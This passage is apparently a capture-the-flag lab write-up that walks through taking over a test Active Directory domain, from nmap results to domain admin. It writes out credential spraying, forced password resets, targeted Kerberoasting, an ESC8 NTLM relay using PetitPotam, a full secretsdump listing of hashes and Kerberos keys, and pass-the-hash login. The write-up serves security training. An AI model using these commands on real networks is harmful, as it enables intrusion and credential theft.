| toFGaPNKm84eDDrL/5xeHZbaRGzHmPep/GVIp4AMOAN1j17vKDBAcfZwWPbBh5HW
| dcNCnf1Hxo/hpOqV46o8yHp6tPFAPq8vCWPuTOwd+0tBa7Fruc64SbJyW+CmPSCH
| nDK0zwz6V/xBGP7R4yMUWyLky+U=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: DISMAY
|   NetBIOS_Domain_Name: DISMAY
|   NetBIOS_Computer_Name: DC1
|   DNS_Domain_Name: dismay.hsm
|   DNS_Computer_Name: DC1.dismay.hsm
|   DNS_Tree_Name: dismay.hsm
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-21T13:40:49+00:00
|_ssl-date: 2026-12-21T13:41:28+00:00; +1s from scanner time.
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49840/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49841/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49853/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49867/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49879/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/21%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B292C8A%P=x86_64-pc-linux-gnu)
SEQ(SP=101%GCD=1%ISR=10F%TI=I%TS=A)
SEQ(SP=104%GCD=1%ISR=105%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.017 days (since Mon Dec 21 13:17:32 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 55651/tcp): CLEAN (Timeout)
|   Check 2 (port 13750/tcp): CLEAN (Timeout)
|   Check 3 (port 41150/udp): CLEAN (Timeout)
|   Check 4 (port 25966/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 2s, deviation: 1s, median: 1s
| smb2-time: 
|   date: 2026-12-21T13:40:50
|_  start_date: N/A

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   187.95 ms 10.200.0.1
2   ...
3   191.67 ms 10.1.169.157

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Dec 21 13:41:30 2026 -- 1 IP address (1 host up) scanned in 114.61 seconds
```
## Initial Access and Privilege Escalation (Nexus to DC1)

#### Nexus HTTP

![alt text](image-5.png)

#### Nexus SMB

![alt text](image-4.png)

#### Nexus RDP

##### We got RDP access let's access it.

![alt text](image-6.png)

```
xfreerdp3 /v:10.1.243.164:3389 /u:'xiao.ge' /p:'AmBZATVjnH4qo8H4' /cert:ignore
```

![alt text](image-7.png)

![alt text](image-8.png)

##### In the Recycle bin found something

![alt text](image-9.png)

##### Restoring all files

![alt text](image-10.png)

##### Enumerating all files

Found Potential users

![at](image-15.png)

Found Potential user and password

![alt](image-16.png)

Found important Detials

![alt-tet](image-17.png)

There is a zip file which is password protected.

![alt text](image-11.png)

We need to exfilterate all files from `Nexus` to my local machine. Previously we got shares access which we have `read` access, let's copy those files on the shares and then dump all data via `smbclient`.

Found all shares location. I will use `WsusContent` share for downloading the files.

![alt text](image-12.png)

Successfully pasted the files in `WsusContent` share.

![alt text](image-13.png)

Downloading the files in Kali Linux

![alt text](image-14.png)

![alt text](image-18.png)

##### Unzipping the 7zip file.

![alt text](image-19.png)

Newbie me i thought `zip2john` will work but `7z2john` saves the day.

![alt text](image-20.png)

![alt text](image-21.png)

Failed - Pushed for further if no attack works we will try again.

![alt text](image-22.png)

##### Let's move on with the Credentials 

Password

![alt](image-16.png)

Users

![alt text](image-24.png)

Updated User list.

![alt text](image-23.png)

##### Password Spraying

Slight change i made a mistake and typed `marcus.v` instead it was `v.marcus`.

![alt text](image-25.png)

Didn't work.

![alt text](image-26.png)

##### Let's move on to the cracking zip file

Rockyou.txt failed let's try the used password we encountered till now.

We got the password for the zip file.

![alt text](image-27.png)

![alt text](image-28.png)

![alt text](image-29.png)

![alt text](image-31.png)

#### here we got the following

```
user: guy.rookie, svc_scanner
pass: O0Aco9FQJQ
```

![alt text](image-30.png)

BOOOOM!!! now we have confirmed credentials on DC2 and DC1

![alt text](image-32.png)

![alt text](image-33.png)

### Bloodhound Enumeration DC2 and DC2

DC2 = ```bloodhound-python -u 'guy.rookie' -p 'O0Aco9FQJQ' -d 'dismay.hsm' -ns 10.1.129.178 -c ALL --zip --dns-tcp```

![alt text](image-34.png)

DC1 = ```bloodhound-python -u 'guy.rookie' -p 'O0Aco9FQJQ' -d 'dismay.hsm' -ns 10.1.169.157 -c ALL --zip --dns-tcp```

![alt text](image-35.png)

#### `Guy.Rookie` has `ForcePasswordChange` rights over `Jena.Yamazaki`.

![alt text](image-36.png)

##### I will Change the user's password on both DC.

DC2

``` net rpc password "jena.yamazaki" "newP@ssword2022" -U "dismay.hsm"/"guy.rookie"%"O0Aco9FQJQ" -S 10.1.129.178 ```

![alt text](image-37.png)

DC1

```net rpc password "jena.yamazaki" "newP@ssword2022" -U "dismay.hsm"/"guy.rookie"%"O0Aco9FQJQ" -S 10.1.169.157```

![alt text](image-38.png)

#### `Jena.Yamazaki` has `GenericAll` rights over `Mike.Silver`.

![alt text](image-39.png)

We got with 2 options:
* [ ] Targetted Kerberoasting
* [ ] Force Password Change

##### Targetted Kerberoasting

DC2

```targetedKerberoast -v -d 'DC2.dismay.hsm' -u 'guy.rookie' -p 'O0Aco9FQJQ'```

![alt text](image-41.png)

DC1

```targetedKerberoast -v -d 'DC1.dismay.hsm' -u 'guy.rookie' -p 'O0Aco9FQJQ'```

![alt text](image-40.png)

Targetted Kerberoasting Failed

##### Force Password Change was Successful

DC2

```net rpc password "mike.silver" "newP@ssword2022" -U "dismay.hsm"/"jena.yamazaki"%"newP@ssword2022" -S 10.1.129.178```

![alt text](image-43.png)

DC1

```net rpc password "mike.silver" "newP@ssword2022" -U "dismay.hsm"/"jena.yamazaki"%"newP@ssword2022" -S 10.1.169.157```

![alt text](image-42.png)

#### `Mike.Silver` has `AddMember` rights over `Shares_operators` group.

![alt text](image-44.png)

As we can see there is no member in this group, so we add ourself in the group.

![alt text](image-45.png)

##### Adding ourself to the group

DC2

```net rpc group addmem "SHARES_OPERATORS" "mike.silver" -U "dismay.hsm"/"mike.silver"%"newP@ssword2022" -S 10.1.129.178```

![alt text](image-46.png)

![alt text](image-48.png)

DC1

![alt text](image-47.png)

![alt text](image-49.png)

### Found Certificate Attacks

Server is vulnerable to ESC8 Certificate Attack.

For reference ![ESC8 Certificate Attack]ESC8 Exploitation(https://www.hackingarticles.in/adcs-esc8-ntlm-relay-to-ad-cs-http-endpoints/)

```certipy-ad find -u 'mike.silver@dismay.hsm' -p newP@ssword2022 -dc-ip 10.1.169.157 -vulnerable -enabled```

![alt text](image-52.png)

![alt text](image-51.png)

#### Starting Relay via `impacket-ntlmrelayx` 

```impacket-ntlmrelayx -t http://10.1.129.178/certsrv/certfnsh.asp -smb2support --adcs --template DomainController```

![alt text](image-54.png)

```python3 PetitPotam.py  -u guy.rookie -p O0Aco9FQJQ 10.200.148.62 10.1.169.157```

![alt text](image-53.png)

![alt text](image-55.png)

![alt text](image-56.png)

dc1$ creds found

![alt text](image-57.png)

Ldap shell using certipy-ad

![alt text](image-58.png)

Bloodhound

![alt text](image-59.png)

Secrets dumps via Impacket-SecretDumps

```
┌──(root㉿kali)-[/home/…/hacksmart/Dismay/DC1/PetitPotam]
└─# impacket-secretsdump 'dismay.hsm'/'dc1$'@10.1.169.157 -hashes ':daacb5547e9ddaf26d17ceff008ec485'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b20bd68c786d847c122ed2b1e8ab60b0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:746e5739a93cf20f26f6952227a3c321:::
dismay.hsm\mike.silver:1108:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
dismay.hsm\wang.kali:1109:aad3b435b51404eeaad3b435b51404ee:3c96bcb2622d45fc301fd72ba3004dd9:::
dismay.hsm\nadia.robin:1110:aad3b435b51404eeaad3b435b51404ee:bd0ff5e06c9ccec992bb8f96d986effb:::
dismay.hsm\jena.yamazaki:1111:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
dismay.hsm\guy.rookie:1112:aad3b435b51404eeaad3b435b51404ee:bfbb44b71a8f029be27d12097fe84d0b:::
DC1$:1000:aad3b435b51404eeaad3b435b51404ee:daacb5547e9ddaf26d17ceff008ec485:::
DC2$:1114:aad3b435b51404eeaad3b435b51404ee:3d5bd7261d7f12ec3cbaa7b54fb6a188:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:1967ef2ca07699ad25d1cd876037987e0e5afafd1d382d94d619ea42701007e4
Administrator:aes128-cts-hmac-sha1-96:1902fb174bd31774a9fa2cf7ad9246e4
Administrator:des-cbc-md5:f2f84f0b13a11f20
krbtgt:aes256-cts-hmac-sha1-96:724d78f497efe782bb98bcbc274545692df9967281d81422835140e0b0e64406
krbtgt:aes128-cts-hmac-sha1-96:5fdf66f8be1aa88afbc45f59455c285a
krbtgt:des-cbc-md5:49c7da376e512c13
dismay.hsm\mike.silver:aes256-cts-hmac-sha1-96:55fb94d62073a4fcd2428dfd6974223ee3a07f683f9bba113cd65853cd7527f2
dismay.hsm\mike.silver:aes128-cts-hmac-sha1-96:06c35ef75bf18a5f50301d669401b9a4
dismay.hsm\mike.silver:des-cbc-md5:ce79dcd01c1aa783
dismay.hsm\wang.kali:aes256-cts-hmac-sha1-96:b900a1896c92240025b1ed558dc5eeb2fd42a6ef58e11d55a50a054c197dca42
dismay.hsm\wang.kali:aes128-cts-hmac-sha1-96:f0dae3685b840c9bdaffa62a908c832a
dismay.hsm\wang.kali:des-cbc-md5:ba0443c25e9decf8
dismay.hsm\nadia.robin:aes256-cts-hmac-sha1-96:b8c2a01ac6a5277a997f4df80171775b6464799a8e64e04eef33fd66fd0a8064
dismay.hsm\nadia.robin:aes128-cts-hmac-sha1-96:9d3edb3f1b741874c009adc57a6020ae
dismay.hsm\nadia.robin:des-cbc-md5:833e83806b8c891a
dismay.hsm\jena.yamazaki:aes256-cts-hmac-sha1-96:3291067c27d6f688b0de024182c43ded0662d52e0a308e2454c38df4c7165cb1
dismay.hsm\jena.yamazaki:aes128-cts-hmac-sha1-96:0b437a550e9f3ed797f5e00d387f490d
dismay.hsm\jena.yamazaki:des-cbc-md5:bcb5ba3462677fa2
dismay.hsm\guy.rookie:aes256-cts-hmac-sha1-96:90f2a550624cc8ea7a57b94e1de18b31cb8b9279175515415a6095a646dd4e4b
dismay.hsm\guy.rookie:aes128-cts-hmac-sha1-96:33b5731de9e30cf521cb7e1308ef79f4
dismay.hsm\guy.rookie:des-cbc-md5:452637490e0db53e
DC1$:aes256-cts-hmac-sha1-96:2ff10652afc3b96944571158cdd7bb146a9a64ec4bee5524615874348e2a125c
DC1$:aes128-cts-hmac-sha1-96:4f0fc0bde9da60993a52e26fe7a5e6ea
DC1$:des-cbc-md5:19929d0e4fc12915
DC2$:aes256-cts-hmac-sha1-96:88bbf66a90b61618da044a56f88ad142295034c8210f57040210761dcaa94f8e
DC2$:aes128-cts-hmac-sha1-96:d55e6c383c6b8c455cbaf8a3d9bd6448
DC2$:des-cbc-md5:2f5d0191671ad61c
[*] Cleaning up...
```

Admin Credentials Found

![alt text](image-60.png)

```evil-winrm -i 10.1.169.157 -u Administrator -H 'b20bd68c786d847c122ed2b1e8ab60b0'```

![alt text](image-61.png)

User.txt

![alt text](image-62.png)

![alt text](image-63.png)

Root is in DC2

![alt text](image-65.png)

![alt text](image-64.png)

![alt text](image-66.png)